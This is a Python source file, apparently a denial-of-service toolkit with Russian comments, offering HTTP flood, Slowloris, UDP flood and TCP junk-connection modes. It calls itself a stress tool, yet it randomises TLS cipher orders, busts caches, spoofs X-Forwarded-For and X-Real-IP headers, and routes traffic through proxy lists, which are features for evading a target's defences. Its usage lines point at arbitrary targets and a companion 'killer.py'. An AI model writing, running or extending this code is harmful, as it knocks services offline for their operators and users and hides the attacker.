# -*- coding: utf-8 -*-
"""stress.py — нагрузочный инструмент: http / slow / udp / tcp.

Переписан из legacy/rose.txt: случайный порядок TLS-шифров на воркер, keep-alive,
кэш-бастер, XFF-спуф, опциональные HTTP-прокси из файла, честная статистика
rps и корректная остановка по Ctrl+C.

    python stress.py http https://target/path -c 200 -d 60
    python stress.py http https://target -c 200 -d 60 -p proxy.txt -k 10
    python stress.py slow https://target -c 400 -d 120
    python stress.py udp 1.2.3.4:443 -c 100 -d 60 -s 1400
    python stress.py tcp 1.2.3.4:443 -c 200 -d 60
    python killer.py --stress http https://target/path -c 200 -d 60
"""
import argparse
import base64
import random
import socket
import ssl
import sys
import threading
import time
import urllib.parse

import web as F

CIPHER_SETS = [
    "ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:"
    "ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:"
    "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384",
    "ECDHE-RSA-CHACHA20-POLY1305:ECDHE-RSA-AES128-GCM-SHA256:"
    "ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES128-GCM-SHA256",
    "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:"
    "ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256",
]

ACCEPT = "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"


class Stats:
    def __init__(self):
        self.lock = threading.Lock()
        self.ok = 0
        self.err = 0

    def inc(self, ok: bool):
        with self.lock:
            if ok:
                self.ok += 1
            else:
                self.err += 1

    def snapshot(self):
        with self.lock:
            return self.ok, self.err


def load_proxies(path):
    """Только http-прокси: CONNECT-туннель поверх socks тут не нужен."""
    if not path:
        return []
    out = []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            if "://" not in line:
                line = "http://" + line
            try:
                u = urllib.parse.urlsplit(line)
            except Exception:
                continue
            if not u.hostname or u.scheme not in ("http", "https"):
                continue
            auth = None
            if u.username is not None:
                raw = f"{u.username}:{u.password or ''}".encode()
                auth = "Basic " + base64.b64encode(raw).decode()
            out.append((u.hostname, u.port or 8080, auth))
    return out


def tls_context():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        ctx.set_ciphers(random.choice(CIPHER_SETS))
    except ssl.SSLError:
        pass
    return ctx


class HTTPWorker(threading.Thread):
    def __init__(self, host, port, tls, base, query, proxies, deadline,
                 stats, keepalive, slow=False):
        super().__init__(daemon=True)
        self.host, self.port, self.tls = host, port, tls
        self.base, self.query = base, query
        self.proxies = proxies
        self.deadline = deadline
        self.stats = stats
        self.keepalive = max(1, keepalive)
        self.slow = slow
        self.ctx = tls_context()

    def _path(self):
        path = self.base or "/"
        sep = "&" if self.query else ""
        return f"{path}?{self.query}{sep}_={random.random():.12f}"

    def _request(self, absolute=False, partial=False):
        path = self._path()
        if absolute:
            scheme = "https" if self.tls else "http"
            path = f"{scheme}://{self.host}:{self.port}{path}"
        entry = F.ua_entry()
        fake_ip = ".".join(str(random.randint(1, 254)) for _ in range(4))
        lines = [
            f"{random.choice(['GET', 'GET', 'GET', 'POST'])} {path} HTTP/1.1",
            f"Host: {self.host}",
            f"User-Agent: {entry['ua']}",
            f"Accept: {ACCEPT}",
            "Accept-Language: en-US,en;q=0.9,ru;q=0.8",
            f"X-Forwarded-For: {fake_ip}",
            f"X-Real-IP: {fake_ip}",
            "Connection: keep-alive" if not partial else "Connection: close",
        ]
        if partial:
            return "\r\n".join(lines).encode() + b"\r\n"
        body = b""
        method = lines[0].split(" ", 1)[0]
        if method == "POST":
            body = f"phone=+7{random.randint(9000000000, 9999999999)}".encode()
            lines.append("Content-Type: application/x-www-form-urlencoded")
            lines.append(f"Content-Length: {len(body)}")
        return ("\r\n".join(lines) + "\r\n\r\n").encode() + body

    def _connect(self):
        if self.proxies and random.random() < 0.95:
            ph, pp, pa = random.choice(self.proxies)
            s = socket.create_connection((ph, pp), timeout=6)
            if self.tls:
                req = (f"CONNECT {self.host}:{self.port} HTTP/1.1\r\n"
                       f"Host: {self.host}:{self.port}\r\n")
                if pa:
                    req += f"Proxy-Authorization: {pa}\r\n"
                req += "\r\n"
                s.sendall(req.encode())
                resp = s.recv(4096)
                if b" 200 " not in resp.split(b"\r\n", 1)[0] + b" ":
                    s.close()
                    raise OSError("proxy CONNECT rejected")
                s = self.ctx.wrap_socket(s, server_hostname=self.host)
            return s, True
        s = socket.create_connection((self.host, self.port), timeout=6)
        if self.tls:
            s = self.ctx.wrap_socket(s, server_hostname=self.host)
        return s, False

    def run(self):
        while time.time() < self.deadline:
            s = None
            try:
                s, via_proxy = self._connect()
                s.settimeout(4)
                for _ in range(self.keepalive):
                    if time.time() >= self.deadline:
                        break
                    s.sendall(self._request(absolute=via_proxy and not self.tls))
                    try:
                        s.recv(2048)
                    except socket.timeout:
                        pass
                    self.stats.inc(True)
                s.close()
            except Exception:
                self.stats.inc(False)
                if s is not None:
                    try:
                        s.close()
                    except Exception:
                        pass


class SlowWorker(threading.Thread):
    """Slowloris: держит соединение, досылает заголовки по строке."""

    def __init__(self, host, port, tls, base, deadline, stats):
        super().__init__(daemon=True)
        self.host, self.port, self.tls = host, port, tls
        self.base = base or "/"
        self.deadline = deadline
        self.stats = stats
        self.ctx = tls_context()

    def run(self):
        while time.time() < self.deadline:
            s = None
            try:
                s = socket.create_connection((self.host, self.port), timeout=6)
                if self.tls:
                    s = self.ctx.wrap_socket(s, server_hostname=self.host)
                s.settimeout(4)
                head = (f"GET {self.base} HTTP/1.1\r\nHost: {self.host}\r\n"
                        f"User-Agent: {F.ua()}\r\nAccept: */*\r\n")
                s.sendall(head.encode())
                for _ in range(80):
                    if time.time() >= self.deadline:
                        break
                    s.sendall(f"X-a{random.randint(1, 9999)}: {random.random()}\r\n".encode())
                    time.sleep(random.uniform(3, 9))
                s.close()
                self.stats.inc(True)
            except Exception:
                self.stats.inc(False)
                if s is not None:
                    try:
                        s.close()
                    except Exception:
                        pass
                time.sleep(0.5)


class UDPWorker(threading.Thread):
    def __init__(self, target, size, deadline, stats, rand_size=False):
        super().__init__(daemon=True)
        self.target = target
        self.size = size
        self.rand_size = rand_size
        self.deadline = deadline
        self.stats = stats

    def run(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        base = bytes(random.getrandbits(8) for _ in range(min(max(self.size, 1), 65000)))
        while time.time() < self.deadline:
            try:
                payload = base
                if self.rand_size:
                    payload = bytes(random.getrandbits(8) for _ in range(random.randint(64, self.size)))
                s.sendto(payload, self.target)
                self.stats.inc(True)
            except OSError:
                self.stats.inc(False)
        s.close()


class TCPWorker(threading.Thread):
    def __init__(self, target, deadline, stats):
        super().__init__(daemon=True)
        self.target = target
        self.deadline = deadline
        self.stats = stats

    def run(self):
        while time.time() < self.deadline:
            try:
                s = socket.create_connection(self.target, timeout=4)
                s.sendall(b"\x16\x03\x01" + bytes(random.getrandbits(8) for _ in range(512)))
                s.close()
                self.stats.inc(True)
            except Exception:
                self.stats.inc(False)


def run_workers(workers, deadline, stats):
    for w in workers:
        w.start()
    start = time.time()
    try:
        while any(w.is_alive() for w in workers):
            time.sleep(1)
            elapsed = max(time.time() - start, 0.001)
            ok, err = stats.snapshot()
            print(f"[+] {ok} ok / {err} err / {ok / elapsed:.0f} rps", flush=True)
    except KeyboardInterrupt:
        print("\n[*] остановка")
        for w in workers:
            w.deadline = time.time()
    for w in workers:
        w.join(timeout=2)
    ok, err = stats.snapshot()
    elapsed = max(time.time() - start, 0.001)
    print(f"[*] итог: {ok} ok, {err} err, {ok / elapsed:.0f} rps avg")
    return ok, err


def main(argv=None):
    ap = argparse.ArgumentParser(description="stress tool: http / slow / udp / tcp")
    sub = ap.add_subparsers(dest="mode", required=True)

    h = sub.add_parser("http")
    h.add_argument("url")
    h.add_argument("-c", "--concurrency", type=int, default=200)
    h.add_argument("-d", "--duration", type=int, default=60)
    h.add_argument("-p", "--proxies")
    h.add_argument("-k", "--keepalive", type=int, default=1)

    sl = sub.add_parser("slow")
    sl.add_argument("url")
    sl.add_argument("-c", "--concurrency", type=int, default=400)
    sl.add_argument("-d", "--duration", type=int, default=120)

    u = sub.add_parser("udp")
    u.add_argument("target", help="host:port")
    u.add_argument("-c", "--concurrency", type=int, default=100)
    u.add_argument("-d", "--duration", type=int, default=60)
    u.add_argument("-s", "--size", type=int, default=1400)
    u.add_argument("--rand-size", action="store_true")

    t = sub.add_parser("tcp")
    t.add_argument("target", help="host:port")
    t.add_argument("-c", "--concurrency", type=int, default=200)
    t.add_argument("-d", "--duration", type=int, default=60)

    args = ap.parse_args(argv)
    deadline = time.time() + args.duration
    stats = Stats()

    if args.mode in ("http", "slow"):
        parsed = urllib.parse.urlsplit(args.url)
        if parsed.scheme not in ("http", "https"):
            print("[!] url must be http:// or https://")
            return 1
        tls = parsed.scheme == "https"
        port = parsed.port or (443 if tls else 80)
        if args.mode == "http":
            proxies = load_proxies(args.proxies)
            print(f"[*] {parsed.scheme}://{parsed.hostname}:{port} threads={args.concurrency} "
                  f"dur={args.duration}s keepalive={args.keepalive} proxies={len(proxies)}")
            workers = [HTTPWorker(parsed.hostname, port, tls, parsed.path or "/",
                                  parsed.query, proxies, deadline, stats, args.keepalive)
                       for _ in range(args.concurrency)]
        else:
            print(f"[*] slow {parsed.scheme}://{parsed.hostname}:{port} "
                  f"threads={args.concurrency} dur={args.duration}s")
            workers = [SlowWorker(parsed.hostname, port, tls, parsed.path or "/",
                                  deadline, stats)
                       for _ in range(args.concurrency)]
    else:
        host, _, p = args.target.rpartition(":")
        if not host or not p.isdigit():
            print("[!] target must be host:port")
            return 1
        target = (host, int(p))
        if args.mode == "udp":
            print(f"[*] udp {host}:{p} threads={args.concurrency} dur={args.duration}s "
                  f"size={args.size}")
            workers = [UDPWorker(target, args.size, deadline, stats, args.rand_size)
                       for _ in range(args.concurrency)]
        else:
            print(f"[*] tcp {host}:{p} threads={args.concurrency} dur={args.duration}s")
            workers = [TCPWorker(target, deadline, stats) for _ in range(args.concurrency)]

    run_workers(workers, deadline, stats)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
